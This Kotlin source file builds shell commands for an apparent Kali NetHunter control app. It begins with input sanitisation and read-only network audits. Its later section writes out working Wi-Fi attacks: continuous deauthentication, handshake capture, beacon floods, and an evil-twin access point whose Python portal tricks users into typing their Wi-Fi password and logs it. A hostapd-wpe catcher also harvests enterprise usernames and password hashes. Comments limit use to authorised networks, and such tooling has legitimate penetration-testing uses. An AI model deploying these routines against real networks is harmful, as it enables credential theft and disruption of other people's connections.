package com.ambry.nhcommander.domain

/**
 * Safe POSIX shell quoting and strict parameter sanitization for defensive host/chroot checks.
 */
object CommandSanitizer {
    private val IFACE_RE = Regex("^[a-zA-Z0-9._-]{1,15}$")
    private val SHELL_META_RE = Regex("""[;&|`$><\\\n\r\t\u0000'"(){}\[\]*?~!]""")
    private val HOSTNAME_RE = Regex(
        """^(?=.{1,253}$)(?:[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?\.)*[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?$"""
    )

    /** Validate that [raw] is a clean IPv4/CIDR, IPv6, or RFC-1123 hostname without shell metacharacters. */
    fun validateTargetSyntax(raw: String): Result<String> {
        val cleaned = raw.trim()
        if (cleaned.isEmpty()) {
            return Result.failure(IllegalArgumentException("Target must not be empty."))
        }
        if (SHELL_META_RE.containsMatchIn(cleaned) || cleaned.contains(' ')) {
            return Result.failure(IllegalArgumentException("Target contains disallowed whitespace or shell metacharacters."))
        }
        if (isValidIpv4Cidr(cleaned) || isValidIpv6Cidr(cleaned)) {
            return Result.success(cleaned)
        }
        if (HOSTNAME_RE.matches(cleaned)) {
            return Result.success(cleaned.lowercase())
        }
        return Result.failure(IllegalArgumentException("Invalid IP, CIDR, or hostname: '$cleaned'."))
    }

    private fun isValidIpv4Cidr(value: String): Boolean {
        val parts = value.split("/")
        if (parts.size > 2) return false
        val octets = parts[0].split(".")
        if (octets.size != 4) return false
        if (!octets.all { o -> o.toIntOrNull()?.let { it in 0..255 } == true }) return false
        if (parts.size == 2) {
            val prefix = parts[1].toIntOrNull() ?: return false
            if (prefix !in 0..32) return false
        }
        return true
    }

    private fun isValidIpv6Cidr(value: String): Boolean {
        val parts = value.split("/")
        if (parts.size > 2 || !parts[0].contains(":")) return false
        if (parts.size == 2) {
            val prefix = parts[1].toIntOrNull() ?: return false
            if (prefix !in 0..128) return false
        }
        return runCatching {
            val addr = java.net.InetAddress.getByName(parts[0])
            addr is java.net.Inet6Address
        }.getOrDefault(false)
    }

    /** Wrap [s] in single quotes for POSIX sh, escaping embedded single quotes. */
    fun shq(s: String): String = "'" + s.replace("'", "'\\''") + "'"

    fun sanitizeInterface(iface: String): String? {
        val trimmed = iface.trim()
        return trimmed.takeIf { IFACE_RE.matches(it) }
    }

    fun sanitizePort(port: Int): Int? = port.takeIf { it in 1..65535 }

    fun buildReadOnlyTlsProbe(target: String, port: Int = 443): String {
        val cleanPort = sanitizePort(port) ?: 443
        val hostOnly = target.substringBefore("/")
        return "timeout 4 openssl s_client -connect ${shq("$hostOnly:$cleanPort")} " +
            "-servername ${shq(hostOnly)} </dev/null 2>&1 | head -n 25 || true"
    }

    fun buildReadOnlyServiceScan(target: String): String {
        return "nmap -sT --top-ports 25 -Pn -T4 --host-timeout 6s ${shq(target)} -oG -"
    }

    fun buildLanDiscovery(subnet: String): String {
        return "nmap -sn -T4 --host-timeout 6s ${shq(subnet)} -oG -; echo '---ARP---'; ip neigh show 2>/dev/null || true"
    }

    fun buildHttpHeadersAudit(target: String): String {
        val hostOnly = target.substringBefore("/")
        return "curl -sI --max-time 4 ${shq("http://$hostOnly")} 2>&1 || " +
            "curl -skI --max-time 4 ${shq("https://$hostOnly")} 2>&1 || echo 'HTTP_UNREACHABLE'"
    }

    fun buildWebHygieneAudit(target: String): String {
        val hostOnly = target.substringBefore("/")
        return "${buildHttpHeadersAudit(target)}; echo '---PATHS---'; " +
            "for p in ${Parsers.WEB_CANARY_PATH} /metrics /actuator /actuator/health /.env /.git/HEAD /swagger /swagger-ui.html /api/health; do " +
            "c=\$(curl -sk -o /dev/null -w '%{http_code}' --max-time 2 ${shq("http://$hostOnly")}\"\$p\" 2>/dev/null || echo 000); " +
            "[ \"\$c\" != \"000\" ] && echo \"PATH_STATUS \$c \$p\"; " +
            "done || true"
    }

    fun buildDnsAudit(): String {
        return "echo '---RESOLV---'; cat /etc/resolv.conf 2>/dev/null || true; " +
            "echo '---LOOKUP---'; getent hosts example.com 2>&1 || dig +time=2 +tries=1 example.com +short 2>&1 || true"
    }

    fun buildRfSelftest(): String {
        return "echo '===RF_DEV==='; iw dev 2>&1 || true; " +
            "echo '===RF_LIST==='; iw list 2>&1 | head -n 50 || true; " +
            "echo '===RF_REG==='; iw reg get 2>&1 || true; " +
            "echo '===RFKILL==='; rfkill list 2>&1 || true"
    }

    // bluetoothctl waits forever when bluetoothd is not running, which would block the whole audit.
    fun buildBleAudit(): String {
        return "if command -v bluetoothctl >/dev/null 2>&1 && pgrep -x bluetoothd >/dev/null 2>&1; then " +
            "echo '===BLE_LIST==='; timeout 5 bluetoothctl devices 2>&1 || true; " +
            "timeout 8 bluetoothctl --timeout 4 scan on >/dev/null 2>&1 || true; " +
            "timeout 5 bluetoothctl devices 2>&1 || true; " +
            "else echo 'NO_BTCTL'; fi"
    }

    fun buildLabRfCheck(iface: String, optIn: Boolean): String {
        val clean = sanitizeInterface(iface) ?: "wlan0"
        return if (!optIn) {
            "echo 'OPT_IN_REQUIRED: Active lab RF verification disabled (toggle Opt-In Lab RF in UI)'"
        } else {
            "iw dev ${shq(clean)} link 2>&1 || true; echo '---SIGNAL---'; iw dev ${shq(clean)} station dump 2>&1 || true"
        }
    }

    // --- Full NetHunter Suite Builders (timeout-bounded, shq-quoted, safe) ---

    private val ALLOWED_SERVICES = setOf("ssh", "apache2", "postgresql", "dnsmasq", "bluetooth", "dbus", "nh-panel", "all")
    private val ALLOWED_SERVICE_ACTIONS = setOf("start", "stop", "restart", "status")
    private val ALLOWED_KEX_ACTIONS = setOf("start", "stop", "status")
    private val NETHUNTER_TOOLS = listOf(
        "nmap", "aircrack-ng", "airodump-ng", "wifite", "hcxdumptool",
        "bettercap", "responder", "sqlmap", "hydra", "nikto", "gobuster",
        "ffuf", "msfconsole", "macchanger", "tcpdump", "tshark", "kismet",
        "bluetoothctl", "hcitool", "tigervncserver", "python3", "curl",
        "openssl", "arpspoof", "mitmproxy", "wpscan", "john", "hashcat",
    )

    fun buildChrootHealth(): String {
        val toolsList = NETHUNTER_TOOLS.joinToString(" ")
        return "echo '===KALI_CHROOT==='; uname -a; df -h / /data 2>/dev/null | head -n 4; " +
            "echo '===NH_TOOLS==='; " +
            "for t in $toolsList; do command -v \"\$t\" >/dev/null 2>&1 && echo \"OK:\$t\" || echo \"MISS:\$t\"; done"
    }

    fun buildServiceControl(service: String, action: String): String? {
        val svc = service.trim().lowercase()
        val act = action.trim().lowercase()
        if (svc !in ALLOWED_SERVICES || act !in ALLOWED_SERVICE_ACTIONS) return null
        if (svc == "all") {
            return when (act) {
                "start" -> "bash /root/start-services.sh 2>&1 || true"
                "stop" -> "bash /root/start-services.sh --stop 2>&1 || true"
                "restart" -> "bash /root/start-services.sh --stop 2>&1 || true; bash /root/start-services.sh 2>&1 || true"
                else -> "bash /root/start-services.sh --status 2>&1 || true"
            }
        }
        if (svc == "nh-panel") {
            return when (act) {
                "start", "restart" -> "pkill -f '/opt/nh-panel/app.py' 2>/dev/null || true; " +
                    "if [ -f /opt/nh-panel/app.py ]; then NH_PANEL_HOST=127.0.0.1 nohup python3 /opt/nh-panel/app.py </dev/null >/tmp/nhpanel.log 2>&1 & fi; " +
                    "sleep 1; pgrep -f '/opt/nh-panel/app.py' >/dev/null 2>&1 && echo 'UP nh-panel' || echo 'DOWN nh-panel'"
                "stop" -> "pkill -f '/opt/nh-panel/app.py' 2>/dev/null || true; echo 'DOWN nh-panel'"
                else -> "pgrep -f '/opt/nh-panel/app.py' >/dev/null 2>&1 && echo 'UP nh-panel' || echo 'DOWN nh-panel'"
            }
        }
        if (svc == "postgresql" && act in setOf("start", "restart")) {
            return "mkdir -p /run/postgresql; chown postgres:postgres /run/postgresql 2>/dev/null || true; " +
                "PV=\$(find /etc/postgresql -maxdepth 1 -mindepth 1 -printf '%f\\n' 2>/dev/null | head -n 1 || true); " +
                "if [ -n \"\$PV\" ]; then pg_ctlcluster \"\$PV\" main $act 2>&1 || true; else service postgresql $act 2>&1 || true; fi"
        }
        return "service ${shq(svc)} ${shq(act)} 2>&1 || true"
    }

    fun buildKexControl(action: String): String? {
        val act = action.trim().lowercase()
        if (act !in ALLOWED_KEX_ACTIONS) return null
        return when (act) {
            "start" -> "if [ ! -s /root/.vnc/passwd ] && [ -f /root/kex-setup.sh ]; then bash /root/kex-setup.sh kalinethunter >/dev/null 2>&1 || true; fi; " +
                "if pgrep -f 'Xtigervnc|Xvnc' >/dev/null 2>&1; then echo 'KEX_ALREADY_RUNNING :1 (127.0.0.1:5901)'; " +
                "else HOME=/root USER=root tigervncserver :1 -localhost yes -geometry 1280x720 -depth 24 2>&1 || vncserver :1 -localhost yes 2>&1 || true; fi; " +
                "ss -tuln 2>/dev/null | grep 5901 || true"
            "stop" -> "HOME=/root USER=root tigervncserver -kill :1 2>&1 || pkill -f 'Xtigervnc|Xvnc' 2>/dev/null || true; echo 'KEX_STOPPED'"
            else -> "echo '===KEX_STATUS==='; (pgrep -af 'Xtigervnc|Xvnc' 2>/dev/null || echo 'KEX_DOWN'); " +
                "ss -tuln 2>/dev/null | grep 590 || true; ls -la /root/.vnc/passwd 2>/dev/null || echo 'NO_VNC_PASSWD'"
        }
    }

    fun buildUsbArsenalStatus(): String {
        return "echo '===USB_CONFIGFS==='; ls -la /config/usb_gadget 2>/dev/null || echo 'NO_CONFIGFS'; " +
            "for g in /config/usb_gadget/*; do [ -d \"\$g\" ] && echo \"GADGET:\$g UDC=\$(cat \"\$g/UDC\" 2>/dev/null) FUNCS=\$(ls \"\$g/configs/b.1\" 2>/dev/null | tr '\\n' ' ')\"; done; " +
            "echo '===HID_NODES==='; ls -la /dev/hidg* 2>/dev/null || echo 'NO_HIDG'; " +
            "echo '===USB_PROP==='; getprop sys.usb.config 2>/dev/null || true; getprop sys.usb.state 2>/dev/null || true"
    }

    fun buildMacInspect(iface: String): String {
        val clean = sanitizeInterface(iface) ?: "wlan0"
        return "if command -v macchanger >/dev/null 2>&1; then macchanger -s ${shq(clean)} 2>&1 || true; " +
            "else ip link show ${shq(clean)} 2>&1 || true; fi"
    }

    fun buildMacChange(iface: String, randomize: Boolean): String {
        val clean = sanitizeInterface(iface) ?: "wlan1"
        val flag = if (randomize) "-r" else "-p"
        return "ip link set ${shq(clean)} down 2>/dev/null || true; " +
            "macchanger $flag ${shq(clean)} 2>&1 || true; " +
            "ip link set ${shq(clean)} up 2>/dev/null || true; " +
            "macchanger -s ${shq(clean)} 2>&1 || true"
    }

    fun buildMonitorModeToggle(iface: String, enable: Boolean): String {
        val clean = sanitizeInterface(iface) ?: "wlan1"
        val mode = if (enable) "monitor" else "managed"
        return "ip link set ${shq(clean)} down 2>&1 || true; " +
            "iw dev ${shq(clean)} set type $mode 2>&1 || true; " +
            "ip link set ${shq(clean)} up 2>&1 || true; " +
            "iw dev ${shq(clean)} info 2>&1 || true"
    }

    fun buildPacketCapture(iface: String, durationSec: Int = 10): String {
        val clean = sanitizeInterface(iface) ?: "wlan0"
        val dur = durationSec.coerceIn(3, 20)
        return "rm -f /tmp/nh_capture.pcap; " +
            "timeout $dur tcpdump -i ${shq(clean)} -c 150 -nn -w /tmp/nh_capture.pcap 2>&1 || true; " +
            "if [ -s /tmp/nh_capture.pcap ] && command -v tshark >/dev/null 2>&1; then " +
            "echo '===PROTO_SUMMARY==='; tshark -r /tmp/nh_capture.pcap -q -z io,phs 2>&1 | head -n 35; " +
            "elif [ -s /tmp/nh_capture.pcap ]; then tcpdump -r /tmp/nh_capture.pcap -nn -c 25 2>&1; " +
            "else echo 'NO_PACKETS_CAPTURED'; fi"
    }

    // --- Active Wi-Fi arsenal (needs a monitor-mode interface; attacker's own lab/network only) ---

    private val BSSID_RE = Regex("^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$")

    fun sanitizeBssid(bssid: String): String? = bssid.trim().takeIf { BSSID_RE.matches(it) }?.lowercase()

    fun sanitizeChannel(channel: String): Int? = channel.trim().toIntOrNull()?.takeIf { it in 1..196 }

    private fun channelLock(iface: String, channel: Int?): String =
        if (channel != null) "iw dev ${shq(iface)} set channel $channel 2>/dev/null || true; " else ""

    /** Continuous deauth of every client of [bssid]; runs until stopped. Returns null on bad input. */
    fun buildDeauth(iface: String, bssid: String, channel: String): String? {
        val i = sanitizeInterface(iface) ?: return null
        val b = sanitizeBssid(bssid) ?: return null
        return channelLock(i, sanitizeChannel(channel)) +
            "echo 'Deauthing all clients of '${shq(b)}'. Tap Stop to end.'; " +
            "aireplay-ng --deauth 0 -a ${shq(b)} ${shq(i)} 2>&1"
    }

    /** Timeout-bounded WPA handshake / PMKID capture: listens, nudges clients to reconnect, then checks the file. */
    fun buildHandshakeCapture(iface: String, bssid: String, channel: String, durationSec: Int = 25): String? {
        val i = sanitizeInterface(iface) ?: return null
        val b = sanitizeBssid(bssid) ?: return null
        val c = sanitizeChannel(channel) ?: return null
        val dur = durationSec.coerceIn(15, 60)
        return "f=/tmp/nh_hs; rm -f \"\$f\"*; iw dev ${shq(i)} set channel $c 2>/dev/null || true; " +
            "echo 'Listening on channel $c for '${shq(b)}' for ${dur}s…'; " +
            "timeout $dur airodump-ng -c $c --bssid ${shq(b)} -w \"\$f\" --output-format pcapng ${shq(i)} >/tmp/nh_hs.log 2>&1 & AP=\$!; " +
            "sleep 3; for n in 1 2 3 4; do aireplay-ng --deauth 6 -a ${shq(b)} ${shq(i)} >/dev/null 2>&1 || true; sleep 4; done; " +
            "wait \$AP 2>/dev/null || true; " +
            "if hcxpcapngtool -o /dev/null \"\$f\"*.pcapng 2>&1 | grep -qiE 'EAPOL|handshake|PMKID'; then " +
            "echo 'CAPTURED: a WPA handshake or PMKID is saved in '\"\$f\"'*.pcapng'; " +
            "else echo 'Nothing captured yet. Try again, move closer, or pick a network with active clients.'; fi"
    }

    /** Continuous beacon flood of fake access points; runs until stopped. */
    fun buildBeaconFlood(iface: String, channel: String): String? {
        val i = sanitizeInterface(iface) ?: return null
        val chan = sanitizeChannel(channel)?.let { "-c $it " } ?: ""
        return "echo 'Flooding fake access points. Tap Stop to end.'; " +
            "mdk4 ${shq(i)} b ${chan}2>&1"
    }

    /** Checks whether [iface] can enter monitor mode, then restores it. Prints MON_OK or MON_NO. */
    fun buildMonitorProbe(iface: String): String {
        val i = sanitizeInterface(iface) ?: return "echo MON_NO"
        return "ip link set ${shq(i)} down 2>/dev/null; " +
            "if iw dev ${shq(i)} set type monitor 2>/dev/null; then echo MON_OK; iw dev ${shq(i)} set type managed 2>/dev/null; else echo MON_NO; fi; " +
            "ip link set ${shq(i)} up 2>/dev/null || true"
    }

    fun sanitizeSsid(ssid: String): String =
        ssid.filter { it.code in 32..126 }.take(32).ifBlank { "Free WiFi" }

    /**
     * Evil-twin / captive-portal rogue AP: open AP + DHCP + DNS catch-all + a login page that
     * records what clients type. Works without monitor mode. Runs until stopped; the EXIT trap
     * restores the interface and clears the NAT rules. Own or authorized networks only.
     */
    fun buildRogueAp(iface: String, ssid: String, channel: String): String? {
        val i = sanitizeInterface(iface) ?: return null
        val name = shq(sanitizeSsid(ssid))
        val ch = sanitizeChannel(channel) ?: 6
        return """
            set -u
            I=${shq(i)}; SSID=$name; CH=$ch; export NH_SSID="${'$'}SSID"
            command -v hostapd >/dev/null || { echo 'hostapd is missing — run the WPA3/evil-twin install first.'; exit 1; }
            cleanup() {
              kill ${'$'}(jobs -p) 2>/dev/null
              [ -n "${'$'}HPID" ] && kill "${'$'}HPID" 2>/dev/null
              [ -f /tmp/nh_dnsmasq.pid ] && kill "${'$'}(cat /tmp/nh_dnsmasq.pid)" 2>/dev/null
              pkill -f /tmp/nh_portal.py 2>/dev/null
              iptables -t nat -D PREROUTING -i "${'$'}I" -p tcp --dport 80 -j DNAT --to-destination 10.0.0.1:8080 2>/dev/null
              ip addr flush dev "${'$'}I" 2>/dev/null
              ip link set "${'$'}I" down 2>/dev/null; iw dev "${'$'}I" set type managed 2>/dev/null; ip link set "${'$'}I" up 2>/dev/null
              [ "${'$'}OLDDNS" = 1 ] && { service dnsmasq start >/dev/null 2>&1 || /etc/init.d/dnsmasq start >/dev/null 2>&1; }
              echo "Rogue AP stopped. ${'$'}I restored."
            }
            HPID=""; OLDDNS=0; trap cleanup EXIT
            rm -f /tmp/nh_creds.log /tmp/nh_dnsmasq.pid
            { echo "interface=${'$'}I"; echo "driver=nl80211"; echo "ssid=${'$'}SSID"; echo "hw_mode=g"; echo "channel=${'$'}CH"; echo "auth_algs=1"; echo "ignore_broadcast_ssid=0"; } > /tmp/nh_hostapd.conf
            pkill -f /tmp/nh_hostapd.conf 2>/dev/null; sleep 1
            ip link set "${'$'}I" down 2>/dev/null; ip addr flush dev "${'$'}I" 2>/dev/null
            hostapd /tmp/nh_hostapd.conf > /tmp/nh_hostapd.log 2>&1 & HPID=${'$'}!
            sleep 3
            if ! grep -qE 'AP-ENABLED|Setup of interface done' /tmp/nh_hostapd.log; then echo 'Could not start the access point:'; tail -n 6 /tmp/nh_hostapd.log; exit 1; fi
            ip addr add 10.0.0.1/24 dev "${'$'}I" 2>/dev/null
            # The chroot's own dnsmasq holds :67/:53; pause it for the attack and restart it on cleanup.
            if pgrep -x dnsmasq >/dev/null 2>&1; then OLDDNS=1; service dnsmasq stop >/dev/null 2>&1 || pkill -x dnsmasq; sleep 1; fi
            { echo "interface=${'$'}I"; echo "bind-interfaces"; echo "except-interface=lo"; echo "dhcp-range=10.0.0.50,10.0.0.150,12h"; echo "dhcp-option=3,10.0.0.1"; echo "dhcp-option=6,10.0.0.1"; echo "address=/#/10.0.0.1"; echo "pid-file=/tmp/nh_dnsmasq.pid"; } > /tmp/nh_dnsmasq.conf
            dnsmasq -C /tmp/nh_dnsmasq.conf > /tmp/nh_dnsmasq.log 2>&1 || echo "[!] dnsmasq did not start (another DNS may hold port 53); DHCP may be limited — see /tmp/nh_dnsmasq.log"
            iptables -t nat -A PREROUTING -i "${'$'}I" -p tcp --dport 80 -j DNAT --to-destination 10.0.0.1:8080 2>/dev/null
            cat > /tmp/nh_portal.py <<'PY'
            import http.server, socketserver, urllib.parse, os, datetime
            SSID = os.environ.get('NH_SSID', 'the network')
            PAGE = ('<!doctype html><meta name=viewport content="width=device-width,initial-scale=1">'
                    '<style>body{font:16px sans-serif;margin:3em auto;max-width:20em}</style>'
                    '<h2>%s</h2><p>You were disconnected. Enter the Wi-Fi password to reconnect.</p>'
                    '<form method=post><input name=pw type=password placeholder="Wi-Fi password" '
                    'style="width:100%%;padding:.6em;margin:.4em 0"><button style="padding:.6em 1.2em">Connect</button></form>') % SSID
            class H(http.server.BaseHTTPRequestHandler):
                def _send(self, body, code=200):
                    self.send_response(code); self.send_header('Content-Type', 'text/html'); self.end_headers(); self.wfile.write(body.encode())
                def do_GET(self): self._send(PAGE)
                def do_POST(self):
                    n = int(self.headers.get('Content-Length', 0) or 0)
                    data = urllib.parse.parse_qs(self.rfile.read(n).decode('utf-8', 'replace'))
                    pw = (data.get('pw') or [''])[0]
                    line = '%s  client=%s  password=%s' % (datetime.datetime.now().isoformat(timespec='seconds'), self.client_address[0], pw)
                    open('/tmp/nh_creds.log', 'a').write(line + '\n'); print('CAPTURED ' + line, flush=True)
                    self._send('<p>Connecting, please wait&hellip;</p>')
                def log_message(self, *a): pass
            socketserver.TCPServer.allow_reuse_address = True
            socketserver.TCPServer(('0.0.0.0', 8080), H).serve_forever()
            PY
            echo "Rogue AP '"${'$'}SSID"' is live on channel ${'$'}CH (10.0.0.1). Captured passwords show here. Tap Stop to end."
            python3 /tmp/nh_portal.py
        """.trimIndent()
    }

    /**
     * WPA-Enterprise credential catcher: a fake 802.1X AP (hostapd-wpe) with the target's name.
     * A device that tries to log in leaks its username and MSCHAPv2 hash. Works in AP mode, no
     * monitor and no DHCP needed. Runs until stopped; the EXIT trap restores the interface.
     */
    fun buildEnterpriseCatch(iface: String, ssid: String, channel: String): String? {
        val i = sanitizeInterface(iface) ?: return null
        val name = shq(sanitizeSsid(ssid))
        val ch = sanitizeChannel(channel) ?: 6
        return """
            set -u
            I=${shq(i)}; SSID=$name; CH=$ch
            command -v hostapd-wpe >/dev/null || { echo 'hostapd-wpe is missing — run the WPA3/evil-twin install first.'; exit 1; }
            cleanup() {
              pkill -f /tmp/nh_wpe.conf 2>/dev/null
              ip addr flush dev "${'$'}I" 2>/dev/null
              ip link set "${'$'}I" down 2>/dev/null; iw dev "${'$'}I" set type managed 2>/dev/null; ip link set "${'$'}I" up 2>/dev/null
              echo "Credential catcher stopped. ${'$'}I restored."
            }
            trap cleanup EXIT
            conf=/tmp/nh_wpe.conf
            grep -vE '^(interface|ssid|channel)=' /etc/hostapd-wpe/hostapd-wpe.conf > "${'$'}conf" 2>/dev/null || { echo 'hostapd-wpe config is missing.'; exit 1; }
            { echo "interface=${'$'}I"; echo "ssid=${'$'}SSID"; echo "channel=${'$'}CH"; } >> "${'$'}conf"
            ip link set "${'$'}I" down 2>/dev/null; ip addr flush dev "${'$'}I" 2>/dev/null
            echo "Fake enterprise Wi-Fi '"${'$'}SSID"' on channel ${'$'}CH. A device that tries to sign in leaks its username and password hash below. Tap Stop to end."
            stdbuf -oL -eL hostapd-wpe "${'$'}conf" 2>&1 | grep --line-buffered -iE 'AP-ENABLED|AP-STA-CONNECTED|username:|challenge:|response:|password:|NETNTLM|mschapv2|identity'
        """.trimIndent()
    }

    fun buildWifiSuiteStatus(): String {
        return "echo '===WIFI_IFACES==='; iw dev 2>&1 || true; " +
            "echo '===WIFI_TOOLS==='; " +
            "for t in aircrack-ng airodump-ng wifite hcxdumptool kismet macchanger iw; do " +
            "command -v \"\$t\" >/dev/null 2>&1 && echo \"OK:\$t\" || echo \"MISS:\$t\"; done"
    }

    fun buildMitmMsfSuiteStatus(): String {
        return "echo '===SUITE_TOOLS==='; " +
            "for t in bettercap responder mitmproxy arpspoof msfconsole sqlmap hydra wpscan john hashcat; do " +
            "command -v \"\$t\" >/dev/null 2>&1 && echo \"OK:\$t\" || echo \"MISS:\$t\"; done; " +
            "echo '===POSTGRES_DB==='; pgrep -x postgres >/dev/null 2>&1 && echo 'PG_UP' || echo 'PG_DOWN'"
    }

    fun buildNiktoScan(target: String): String {
        val hostOnly = target.substringBefore("/")
        return "if command -v nikto >/dev/null 2>&1; then " +
            "timeout 20 nikto -h ${shq("http://$hostOnly")} -maxtime 15s -Tuning 123b -nointeractive 2>&1 | head -n 60 || true; " +
            "else echo 'NIKTO_UNAVAILABLE'; fi"
    }

    fun buildDirDiscovery(target: String): String {
        val hostOnly = target.substringBefore("/")
        val baseUrl = "http://$hostOnly"
        return "for p in /admin /login /api /api/health /swagger /swagger-ui.html /.env /.git/HEAD /metrics /actuator /robots.txt /sitemap.xml /backup /config; do " +
            "c=\$(curl -sk -o /dev/null -w '%{http_code}' --max-time 2 ${shq(baseUrl)}\"\$p\" 2>/dev/null || echo 000); " +
            "[ \"\$c\" != \"000\" ] && echo \"DIR_STATUS \$c \$p\"; done; " +
            "command -v ffuf >/dev/null 2>&1 && echo 'OK:ffuf' || true; " +
            "command -v gobuster >/dev/null 2>&1 && echo 'OK:gobuster' || true"
    }

    fun buildNmapDeepRecon(target: String): String {
        return "timeout 25 nmap -sV --version-light --top-ports 50 -Pn -T4 --host-timeout 20s ${shq(target)} -oG - 2>&1 || true"
    }
}
